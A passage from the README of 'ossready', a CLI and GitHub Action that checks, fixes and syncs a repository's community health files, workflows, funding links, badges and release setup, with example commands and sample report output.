- `--fix` with a known GitHub owner (`--github-owner`, `package.json` links or the git remote) adds a catch-all `* @owner` rule to a CODEOWNERS file that has no rules at all (ossready's own placeholder is rewritten as the owner template); anything else is listed under "Not fixed automatically". `--json` adds `codeownersRules: { "file", "rules", "ownedRules", "problems": [{ "line", "kind", "value", "reason" }], "shadowed" }`, and `--sarif` / `--annotations` raise one warning per problem at its line.
- Without a CODEOWNERS file the check does not run; the `codeowners` check (which `--fix` can write) fails instead. The CODEOWNERS `ossready init --github-owner` scaffolds and this repo's own pass it.

### Funding links (`funding-links`)

A `.github/FUNDING.yml` can exist (so the `funding` check passes) and still show no Sponsor button: every platform commented out, as in the file `ossready init` writes without a GitHub owner, or keys and values GitHub cannot use. When the repo has one, `doctor` reads the file the `funding` check found and flags:

- a file with no platform that has a value (only comments, blank lines or empty keys), so GitHub shows no Sponsor button;
- keys GitHub does not support, with the spelling it wants where there is an obvious one (`Patreon` → `patreon`, `ko-fi` → `ko_fi`, `buymeacoffee` → `buy_me_a_coffee`; PayPal links go under `custom`), and keys listed twice;
- more values than a platform takes: four for `github` and `custom`, one for every other platform;
- template placeholders (`YOUR_GITHUB_USERNAME`, `USERNAME`, `<owner>`, `LINK1`, `https://example.com/…`), GitHub usernames GitHub cannot have (`@octocat`), `custom` links that are not full `http://` / `https://` URLs (GitHub treats `paypal.me/you` as a path on github.com), and Tidelift values that are not `platform-name/package-name` with one of `npm`, `pypi`, `rubygems`, `maven`, `packagist` or `nuget`;
- lines that are not `platform: value`, `platform: [a, b]` or a `- item` under a platform.

```text
  Funding links (.github/FUNDING.yml, recommended):
    ⚠ Funding links GitHub can show — 2 problems:
      .github/FUNDING.yml line 2: key paypal is not a platform GitHub supports; put PayPal links under `custom`
      .github/FUNDING.yml line 3: paypal.me/octocat is not a complete `http://` or `https://` URL, so GitHub treats it as a path on github.com
```

- It checks the form of each value offline; whether the account exists or is enrolled in GitHub Sponsors is still up to GitHub. Every platform GitHub documents is accepted (`github`, `patreon`, `open_collective`, `ko_fi`, `tidelift`, `community_bridge`, `liberapay`, `issuehunt`, `polar`, `buy_me_a_coffee`, `thanks_dev`, `custom`, plus the older `lfx_crowdfunding`).
- `--fix` with a known GitHub owner adds `github: [owner]` to a funding file with no entries at all (ossready's own no-owner file is rewritten as the owner template); anything else is listed under "Not fixed automatically". `--json` adds `fundingLinks: { "file", "entries", "platforms", "problems": [{ "line", "kind", "value", "reason" }] }`, and `--sarif` / `--annotations` raise one warning per problem at its line.
- Without a funding file the check does not run; the `funding` check (which `--fix` can write) fails instead. Projects that do not take donations can `--skip funding,funding-links`. The FUNDING.yml `ossready init --github-owner` scaffolds and this repo's own pass it.

### Issue templates GitHub can show (`issue-template-rules`)

The `issue-templates` check passes as soon as any template file exists in `.github/ISSUE_TEMPLATE/`, but GitHub silently leaves a template out of the New issue chooser when it cannot read it. When that folder has templates or a `config.yml`, `ossready doctor` reads them the way GitHub validates them:

- Issue forms (`.yml` / `.yaml`): non-empty `name` (longer than 3 characters), `description` and `body`; only the top-level keys GitHub allows; at least one field that is not `markdown`; a supported `type` on every field, with `attributes.label` (`attributes.value` for `markdown`); `id`s that are unique and use only letters, numbers, `-` and `_`.
- Markdown templates (`.md`, except a `README.md`): `---` front matter with `name` and `about`.
- Every template name is unique across forms and Markdown templates.
- `config.yml`: `blank_issues_enabled` is a boolean, and every contact link has `name`, an `http(s)://` `url` and `about`.

Failures list each problem with its file and line (`--sarif` / `--annotations` point at the line; `--json` adds `issueTemplateRules`). Report-only. Only block-style YAML is read, without a YAML library, so a form written in flow style (`body: [...]`) is not checked field by field. The templates `ossready init` scaffolds and this repo's own pass.

### Dependabot config GitHub can run (`dependabot-rules`)

The `dependabot` check passes as soon as `.github/dependabot.yml` or `.github/dependabot.yaml` exists, but GitHub rejects or cannot run a configuration that breaks its [Dependabot options](https://docs.github.com/en/code-security/reference/supply-chain-security/dependabot-options-reference). When a config exists, `ossready doctor` checks:

- `version: 2`, a non-empty `updates` list, and only known top-level keys (`version`, `updates`, `registries`, `multi-ecosystem-groups`, and the legacy `enable-beta-ecosystems`).
- Each entry has a supported `package-ecosystem` and exactly one of `directory` or `directories`.
- Each entry has a supported `schedule.interval` (`daily`, `weekly`, `monthly`, `quarterly`, `semiannually`, `yearly` or `cron`, which needs `cronjob`), or inherits one from its multi-ecosystem group; `schedule.day`, when set, is a weekday name.
- No two entries update the same ecosystem in the same directory on the same target branch.

Failures list each problem with its file and line (`--sarif` / `--annotations` point at the line; `--json` adds `dependabotRules`). Report-only. Without a Dependabot config the check does not run; the `dependabot` check fails instead. The config `ossready init` scaffolds and this repo's own pass.

### Reporting contacts (`report-contacts`)

A Code of Conduct that says "report to `conduct@example.com`", or a security policy whose advisory link is `github.com/OWNER/…`, passes the `code-of-conduct` and `security` checks while sending every harassment or vulnerability report nowhere. When the repo has either file, `doctor` reads the ones those checks found and flags:

- email addresses on domains reserved for documentation and testing, which never receive mail: `example.com`, `example.org`, `example.net` (and their subdomains), `*.example`, `*.invalid`, `*.test` and `localhost`;
- the Contributor Covenant's own fill-ins, such as `[INSERT CONTACT METHOD]` and `[INSERT EMAIL ADDRESS]`;
- GitHub links to placeholder owners: `github.com/OWNER/…`, `github.com/YOUR_USERNAME/…`, `github.com/<owner>/…`.

```text
  Reporting contacts (CODE_OF_CONDUCT.md, SECURITY.md, recommended):
    ⚠ Real reporting contacts — 3 placeholders:
      CODE_OF_CONDUCT.md line 46: conduct@example.com is a placeholder address on a reserved domain that never receives mail
      SECURITY.md line 19: github.com/OWNER/ links a placeholder GitHub owner, not a real account
      SECURITY.md line 21: security@example.com is a placeholder address on a reserved domain that never receives mail
```

- Text inside `<!-- -->` comments is ignored, so maintainer notes do not count. Whether a real-looking address is monitored is still up to you.
- `--fix` with a known GitHub owner (or `--coc-email`) replaces the placeholders `ossready init` writes without an owner: the Code of Conduct's `conduct@example.com` becomes the `--coc-email` address or a link to the owner's profile, and SECURITY.md's no-owner reporting block becomes the owner's advisory link (keeping a real `--security-email`). Other placeholders are listed under "Not fixed automatically". `--json` adds `reportContacts: { "files", "problems": [{ "file", "problems": [{ "line", "kind", "value" }] }] }`, and `--sarif` / `--annotations` raise one warning per placeholder at its line.
- Without a Code of Conduct or security policy the check does not run; `code-of-conduct` / `security` fail instead. Scaffolds made with `--github-owner` (or an inferred owner) and this repo's own files pass it.

### Tracked environment files and dependencies (`tracked-files`)

`.gitignore` does not stop git from tracking a file that was added before the ignore rule or with `git add -f`. Inside a git work tree, `ossready doctor` lists the names of staged and committed files under the audited directory and warns about `.env`, `.env.*` (such as `.env.local` and `.env.production`) and `node_modules`, even when there is no root `.gitignore`. Templates such as `.env.example`, `.env.sample` and `.env.template` are allowed, as are untracked local files. The check never reads file contents. Files under one `node_modules` directory are reported together.

To fix it, run `git rm -r --cached -- <path>` (the local copy stays on disk) and add the path to `.gitignore`. If a secret was pushed, rotate it, because it remains in git history. `--fix` does not change the git index. Skipped outside a git work tree or when git is unavailable.

### README badges (`readme-badges`)

`doctor` builds the badge block `ossready badges` would generate for the repo and compares it with the one between `<!-- ossready:badges:start -->` and `<!-- ossready:badges:end -->` in the root `README.md`:

```text
  README badges (README.md, recommended):
    ⚠ README badges — README.md has no <!-- ossready:badges:start --> … <!-- ossready:badges:end --> badge block — run `ossready badges --write` or `ossready doctor --fix`.
```

- It warns when the markers are missing, when the block is out of date (for example after adding `codeql.yml` or a license), or when only one marker is present.
- The GitHub owner comes from `doctor --github-owner`, then GitHub URLs in `package.json`, then the repo's own `origin` remote (the same sources as `--fix`; `git config github.user` is not used). Without an owner the expected block has only the badges that don't need one, so a fresh scaffold without an owner still passes.
- The README is the root `README.md` in any case (`readme.md`, `Readme.md`) or `README.markdown`, so the check, `--fix` and `ossready badges --write` work on case-sensitive file systems such as GitHub Actions runners and edit that file instead of creating a second `README.md`. No root Markdown README means the check is skipped, not failed. `--json` includes `readmeBadges: { "status": "checked", "file": "README.md", "state": "current" | "missing" | "outdated" | "malformed", "owner", "badges": [...], "needsOwner": [...] }` or `{ "status": "skipped", "reason": "..." }`.

### ossready-managed files (`managed-files`)

`doctor` runs the same comparison as [`ossready sync`](#ossready-sync) (a dry run, in-process) and warns when a file that still carries the ossready marker line differs from what the current templates render for the repo:

```text
  ossready-managed files (recommended):
    ⚠ ossready-managed files up to date — 1 stale:
      .github/workflows/stale.yml (+1 -1)
      Preview with `ossready sync`, then apply with `ossready sync --write` or `ossready doctor --fix`.
```

- Only marked files count. A missing managed file, or one whose marker line you deleted, never fails this check (the other checks already cover whether the file exists).
- When no file in the repo carries the marker, the check is skipped and not counted.
- The values come from the same sources as `sync` and `--fix` (`doctor --github-owner`, `package.json`, lockfiles, the `origin` remote), and a file that would need the owner to re-render is reported, not failed.
- `--json` includes `managedFiles: { "status": "checked", "files": [{ "path", "status", "managed", "reason"?, "added"?, "removed"? }], "stale": [...] }` or `{ "status": "skipped", "reason": "..." }`, where `status` is sync's `up-to-date`, `outdated`, `missing`, or `skipped`.

### `--fix`

`ossready doctor --fix` writes only the files behind failing checks, using the same templates as `ossready init`, and **never overwrites** anything that already exists. It does not touch `tsconfig.json` or `src/`. The only `package.json` change it makes is adding missing `repository` / `bugs` / `homepage` links, and only when the GitHub owner is known (from `--github-owner`, existing GitHub URLs in `package.json`, or the `origin` git remote); otherwise it lists `pkg-links` under "Not fixed automatically" with the `--github-owner` command to run. Keys that already exist are never changed. The other publish-readiness checks are report-only and listed under "Not fixed automatically". `workflow-actions` is report-only too: `--fix` never rewrites unmarked workflows and lists it under "Not fixed automatically" with a hint to bump the pins or let Dependabot's `github-actions` ecosystem do it, and to use `ossready sync --write` for ossready-managed workflows. For `managed-files`, `--fix` runs the same write as `ossready sync --write` (never `--force`, never `--add-missing`), so only stale files that still carry the marker are updated, and it lists them under "Updated stale ossready-managed files". For `readme-badges`, `--fix` runs the same write as `ossready badges --write` (only the text between the markers changes, and it runs after the other files and links are written) when the owner is known; without one it lists `readme-badges` under "Not fixed automatically" with `ossready badges --write --github-owner <you>`, and a README with only one marker is left for you to fix. A README that `--fix` creates gets the badge block for what the repo has. A missing `AGENTS.md` is filled together with `.github/copilot-instructions.md`, using the detected package manager's commands. Values are inferred from the repo:

| Value | Inferred from | Override |
|-------|---------------|----------|
| Project name / description | `package.json` `name` / `description` (falls back to the folder name) | — |
| GitHub owner (CODEOWNERS, SECURITY, SUPPORT, FUNDING, CITATION, `package.json` links, README badges) | `package.json` `repository` / `bugs` / `homepage`, then the `origin` git remote | `--github-owner <owner>` |
| Copyright holder / CITATION author | `package.json` `author` | `--author <name>` |
| License | `package.json` `license` (`MIT` or `Apache-2.0`) | `--license mit\|apache-2.0` |
| Package manager (CI template, AGENTS.md) | `pnpm-lock.yaml` / `bun.lock(b)` / `yarn.lock` or `.yarnrc.yml`, then `package.json` `packageManager`, else npm | — |
| Code of Conduct contact | GitHub owner link | `--coc-email <email>` |
| Security contact email | _(omit — advisory form / placeholder only)_ | `--security-email <email>` |

Picking a license is a legal decision, so `--fix` leaves `LICENSE` missing (and the check failing) unless the license is `MIT` / `Apache-2.0` in `package.json` or passed with `--license`. If `--fix` adds `.github/workflows/ci.yml`, review it before pushing: the template runs `lint`, `format:check`, `test`, and `build` scripts that an older repo may not have. `--json` output includes a `fix` object listing created, existing, and skipped files, plus `packageJson.add` when links were added, `readmeBadges` when the badge block was written, and `managedFiles.update` when stale managed files were updated.

ossready dogfoods this: its own community health files are generated from the same templates, `tests/dogfood.test.ts` keeps them in sync, and CI runs `ossready doctor . --strict` on every push and pull request (currently 47/47: 19 file checks, 13 `package.json` checks, `workflow-actions`, `workflow-permissions`, `workflow-injection`, `workflow-untrusted-checkout`, `dependabot-actions`, `codeowners-rules`, `funding-links`, `issue-template-rules`, `dependabot-rules`, `report-contacts`, `gitignore-rules`, `tracked-files`, `readme-links`, `readme-badges`, and `managed-files`). Its `AGENTS.md` is written for ossready itself (real commands and guard tests), so it is checked for presence rather than byte-compared to the template.

### GitHub Action

This repo is also a GitHub Action that builds ossready from source and runs `ossready doctor` in your workflow, so you don't need an npm install step. It prints the report in the log, appends the Markdown report to the job summary, and can write SARIF for code scanning. The step fails when doctor does (missing required checks, or recommended ones with `strict: true`).

```yaml
jobs:
  ossready:
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      security-events: write # only for the SARIF upload
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 22
      - uses: YasinzHyper/ossready@main # or pin a commit SHA
        with:
          strict: true
          skip: funding,citation
          sarif-file: ossready.sarif
      - uses: github/codeql-action/upload-sarif@v4
        if: always()
        with:
          sarif_file: ossready.sarif
          category: ossready
```

| Input         | Default | Description                                                                                    |
| ------------- | ------- | ---------------------------------------------------------------------------------------------- |
| `directory`   | `.`     | Directory to audit, relative to the workspace                                                  |
| `strict`      | `false` | `true` also fails on missing recommended checks (`doctor --strict`)                            |
| `check`       |         | Only run these check ids, comma-separated (`ossready doctor --list`)                           |
| `skip`        |         | Skip these check ids, comma-separated                                                          |
| `config`      |         | Read doctor settings from this JSON file instead of `.ossreadyrc` / `package.json`            |
| `job-summary` | `true`  | Append the Markdown report to the job summary                                                  |
| `sarif-file`  |         | Also write a SARIF 2.1.0 report to this path for `upload-sarif`                                |

| Output                | Description                                                                         |
| --------------------- | ----------------------------------------------------------------------------------- |
| `result`              | `passed` or `failed`, the outcome of the doctor run                                 |
| `sarif-file`          | Path of the SARIF report (empty when `sarif-file` was not set)                      |
| `passed`              | Number of checks that passed                                                        |
| `total`               | Number of checks that ran, after `check` / `skip` and project config                |
| `score`               | `passed/total`, e.g. `38/38`                                                        |
| `missing-required`    | Number of required checks that failed                                               |
| `missing-recommended` | Number of recommended checks that failed (these fail the step only with `strict`)   |

The counts come from the same audit as the step's result, so later steps can use them in a PR comment, a badge, or a custom gate (for example, fail only when `missing-recommended` grows). They are empty when doctor could not run at all, such as with an unknown check id. The action needs Node.js 22.12+ on the runner, so keep the `actions/setup-node` step; it stops with a clear error otherwise. Project config (`.ossreadyrc` / `package.json#ossready`) applies as it does on the command line, and inputs reach the shell only through environment variables, never through `${{ }}` in scripts.

## `ossready sync`

Scaffolded a while ago? `ossready sync [directory]` brings the files that `ossready init` owns up to date with the current templates: the workflows (`ci`, `release`, `publish`, `codeql`, `dependency-review`, `scorecard`, `stale`, `lock`), `.github/dependabot.yml`, the Issue Forms (`bug_report.yml`, `feature_request.yml`, `config.yml`), `.github/PULL_REQUEST_TEMPLATE.md`, and `.editorconfig`. It never touches README, LICENSE, `package.json`, SECURITY.md, CODE_OF_CONDUCT.md, CONTRIBUTING.md, or your source code.

```bash
ossready sync .                 # dry run: one line per file, with a unified diff for each change
ossready sync . --quiet         # dry run with a +added -removed summary instead of diffs
ossready sync . --write         # apply the changes
ossready sync . --add-missing   # also plan managed files that don't exist yet (add --write to create them)
ossready sync . --force         # also update files without the marker line (see below)
ossready sync . --json          # machine-readable result
ossready sync . --github-owner <you> --package-manager pnpm   # override the inferred values
```

```text
ossready sync (dry run) → /path/to/my-lib
  Templates rendered for "my-lib", npm, owner octo

  ✔ .github/workflows/ci.yml — up to date
  ~ .github/workflows/stale.yml — would update (+1 -1)
      --- a/.github/workflows/stale.yml
      +++ b/.github/workflows/stale.yml
      @@ -16,7 +16,7 @@
      ...
      -        uses: actions/stale@v9
      +        uses: actions/stale@v11
      ...
  + .github/workflows/dependency-review.yml — missing (would create only with --add-missing)
  · .github/workflows/codeql.yml — skipped (not managed by ossready: no marker line; --force overwrites it)
```

- **Dry run by default.** Nothing is written without `--write`. The exit code is `0` when everything is up to date and `1` when changes are pending, so `ossready sync` works as a CI check. After a successful `--write` it is `0`. `ossready doctor` runs the same comparison as its `managed-files` check, and `doctor --fix` applies it.
- **Ownership marker.** Every managed file starts with the marker line: ``# Managed by ossready — edit freely; `ossready sync` previews template updates (delete this line to opt out)`` in YAML and `.editorconfig`, and the same text as an HTML comment (``<!-- Managed by ossready — … -->`` followed by a blank line) in the Markdown PR template. `sync` only updates files whose first line is still that marker. Files without it are reported as `skipped (not managed by ossready …)` and left alone unless you pass `--force`. If an unmarked file matches the template exactly (for example one scaffolded before the marker existed), the reason says so, and `--force` adopts it by adding the line.
- **Your repo's real values.** Templates are rendered by the same code as `ossready init`, with the values `doctor --fix` infers: the name from `package.json`, the GitHub owner from `package.json` links or the `origin` remote, and the package manager from lockfiles or the `packageManager` field. A fresh scaffold without a lockfile falls back to the setup steps in its managed `ci.yml`. `--github-owner` and `--package-manager` override the inferred values.
- **No owner.** Files that embed the GitHub owner (the Issue Forms `config.yml` security link) are compared with the `OWNER` placeholder version. If yours already names a real owner, `sync` skips it and asks for `--github-owner`, so it never writes placeholders over real URLs.
- `--json` prints `{ directory, write, options: { name, packageManager, githubOwner }, files: [{ path, status, pending, written, reason?, added?, removed?, diff? }], pending, written, ok }`, where `status` is `up-to-date`, `outdated`, `missing`, or `skipped`.

### Managed files

A file is managed when its rendering depends only on values ossready can read back from the repo (name, owner, package manager) and it isn't something you are expected to rewrite:

| Managed (carries the marker) | Not managed, and why |
|------------------------------|----------------------|
| `.github/workflows/*.yml` (all eight templates) | README.md, LICENSE, `package.json`, CHANGELOG.md, `src/`: yours from day one |
| `.github/dependabot.yml` | SECURITY.md: embeds the `--security-email` contact (not recoverable from the repo) and a supported-versions table you are meant to edit |
| `.github/ISSUE_TEMPLATE/*.yml` (bug, feature, config) | CODE_OF_CONDUCT.md: embeds the `--coc-email` contact (not recoverable from the repo) |
| `.github/PULL_REQUEST_TEMPLATE.md` (HTML comment marker) | CONTRIBUTING.md, SUPPORT.md, AGENTS.md: meant to be rewritten for your project |
| `.editorconfig` (`#` marker) | CODEOWNERS, FUNDING.yml, CITATION.cff: filled in by hand |

**Opting a file out:** delete its marker line (the first line) and edit freely. From then on `sync` reports it as skipped, `doctor`'s `managed-files` check ignores it, and `doctor --fix` never touches it. Put the line back (or run `ossready sync --force` on a file that matches the template) to opt back in.

ossready runs `ossready sync .` on itself in CI and has nothing pending: its `codeql`, `lock`, `stale`, `scorecard`, and `publish` workflows, `dependabot.yml`, Issue Forms, PR template, and `.editorconfig` carry the marker and match the templates byte for byte (`tests/dogfood.test.ts`). Three files are intentional exceptions. ossready's `ci.yml` has jobs the template doesn't (the doctor and sync dogfood steps, the scaffold e2e jobs, and packed-install), so it has no marker and is reported as skipped. `release.yml` and `dependency-review.yml` aren't used here, so they're reported as missing, and only `--add-missing` would create them. CI also runs `ossready sync` on fresh npm, pnpm, Yarn, bun, and no-owner scaffolds, where it must find nothing pending.

## `ossready badges`

`ossready badges [directory]` prints a Markdown block of README badges for a repo, based on what it finds there:

| Badge | Shown when | Source |
|-------|------------|--------|
| CI | `.github/workflows/ci.yml` exists | GitHub's native workflow badge |
| npm version, npm downloads | `package.json` has a `name` and isn't `"private": true` | shields.io |
| License | `package.json` `license` (an SPDX id or expression such as `MIT OR Apache-2.0`), or a recognisable `LICENSE` / `LICENCE` / `COPYING` file (MIT, Apache-2.0, ISC, BSD, GPL, MPL-2.0, …); for `"SEE LICENSE IN <file>"` the licence recognised in that file, and no badge when it is a custom text. Links to the licence file | shields.io |
| OpenSSF Scorecard | `.github/workflows/scorecard.yml` exists | shields.io |
| CodeQL | `.github/workflows/codeql.yml` exists | GitHub's native workflow badge |

```bash
ossready badges .                         # print the block
ossready badges . --json                  # badges, URLs, owner, and repo as JSON
ossready badges . --write --dry-run       # show what --write would change
ossready badges . --write                 # insert or update the block in README.md
ossready badges . --github-owner me --repo my-lib   # override the inferred owner / repo
ossready badges . --repo me/my-lib        # same, in one flag
```

With `--write`, the block goes between `<!-- ossready:badges:start -->` and `<!-- ossready:badges:end -->` in README.md (or the existing root `readme.md` / `Readme.md` / `README.markdown`; a new `README.md` is created only when there is none), with a blank line around the badges so it stays Prettier-formatted. If the markers aren't there yet, it is inserted right after the first `#` heading (or at the top when there is none). Only the text between the markers is ever replaced, and running `--write` again on an unchanged repo gives no diff. `ossready init` writes the same block into new projects, and `ossready doctor` checks it (`readme-badges`).

The owner comes from GitHub URLs in `package.json` (`repository`, `bugs`, `homepage`), then the sources [`init`](#github-owner) uses (`origin` remote of the nearest Git repository, then `git config github.user`); the repo name comes from those `package.json` URLs, then the `origin` remote, then `package.json` `name` (without its scope), then the folder name. Without an owner, the CI, CodeQL, and Scorecard badges are left out and a hint suggests `--github-owner`; `--write` then exits `1` without touching README.md. ossready's own badge block above is generated this way, and `tests/badges.test.ts` checks it stays current.

## Examples

These assume a global install (see [Install](#install)); for a one-off run, put `npx ossready-cli` in place of `ossready`.

```bash
# Interactive: answer the questions, Enter accepts each default
ossready init cool-cli

# MIT + npm (default), no questions
ossready init cool-cli --name cool-cli --description "A cool CLI" --yes

# Custom copyright holder
ossready init cool-cli --name cool-cli --author "Jane Doe"

# Real GitHub owner URLs (badges, package.json, CODEOWNERS)
ossready init cool-cli --name cool-cli --github-owner YasinzHyper

# Scaffolded without an owner? Add the package.json links and owner badges later
cd cool-cli && ossready doctor --fix --github-owner YasinzHyper

# Pick up newer workflow templates in an existing scaffold (review the diff, then write)
cd cool-cli && ossready sync && ossready sync --write

# Add CI / npm / license / Scorecard / CodeQL badges to an existing README
cd my-old-lib && ossready badges --write

# Custom Code of Conduct contact
ossready init cool-cli --name cool-cli --coc-email mods@example.org

# Security advisory form + private email contact
ossready init cool-cli --name cool-cli --github-owner YasinzHyper --security-email security@example.com

# Apache-2.0 + pnpm
ossready init enterprise-kit \
  --license apache-2.0 \
  --package-manager pnpm

# Yarn (Berry via Corepack)
ossready init yarn-kit --package-manager yarn

# Preview the plan first
ossready init my-app --dry-run

# Existing folder — overwrite carefully
ossready init . --name my-app --force
```

## Releasing (this package)

`ossready` is set up for npm with `publishConfig.access: public` and a Publish workflow. Publishing is maintainer-only and needs explicit approval — see [CONTRIBUTING.md](CONTRIBUTING.md#releasing) for the full checklist.

1. Bump `version` in `package.json` and update [CHANGELOG.md](CHANGELOG.md).
2. Commit, push, and create a GitHub Release for the version (for example `v0.2.0`).
3. On `release: published`, [.github/workflows/publish.yml](.github/workflows/publish.yml) runs test + build, then `npm publish --access public --provenance` (skipped if that version is already on npm).

**One-time setup (recommended — Trusted Publishing / OIDC):** on [npmjs.com](https://www.npmjs.com/) open the `ossready-cli` package → **Settings** → **Trusted Publisher** → add **GitHub Actions** for owner `YasinzHyper`, repository `ossready`, workflow filename `publish.yml` (no environment unless you add one). With that configured you do not need `NPM_TOKEN`; provenance is attached via OIDC. Trusted publishing requires npm CLI 11.5.1+ (and Node 22.14+); the workflow upgrades npm after `setup-node` because Node 22 ships npm 10.x.

**Fallback:** add an npm Automation token as the repository secret `NPM_TOKEN` (Settings → Secrets and variables → Actions) only when Trusted Publishing is unavailable. The workflow sets `NODE_AUTH_TOKEN` only when that secret is non-empty, so an empty value does not block OIDC.

## Development (this repo)

```bash
npm install
npm run build
npm test
npm run docs:gen                     # regenerate docs/checks.md and docs/commands.md (tests fail when they drift)
node dist/cli.js --help
node dist/cli.js init /tmp/demo --name demo --force
node dist/cli.js init /tmp/demo --name demo --dry-run
node dist/cli.js init /tmp/demo --dry-run          # interactive in a terminal
node dist/cli.js init /tmp/demo --dry-run --yes    # same, without prompts
node dist/cli.js doctor /tmp/demo
node dist/cli.js doctor . --strict   # this repo should pass 38/38
node dist/cli.js doctor --list       # the check catalogue (src/checks.ts)
node dist/cli.js doctor /tmp/legacy --fix --dry-run
node dist/cli.js sync .              # this repo: nothing pending (ci.yml skipped, release / dependency-review missing)
node dist/cli.js sync /tmp/demo --write
node dist/cli.js badges . --write    # refresh this README's badge block (no diff when current)
```

See [CONTRIBUTING.md](CONTRIBUTING.md) for the project layout and how to add a scaffolded file. AI coding agents should read [AGENTS.md](AGENTS.md).

## License

MIT © Mohammed Yasin Zuhayr ([YasinzHyper](https://github.com/YasinzHyper))
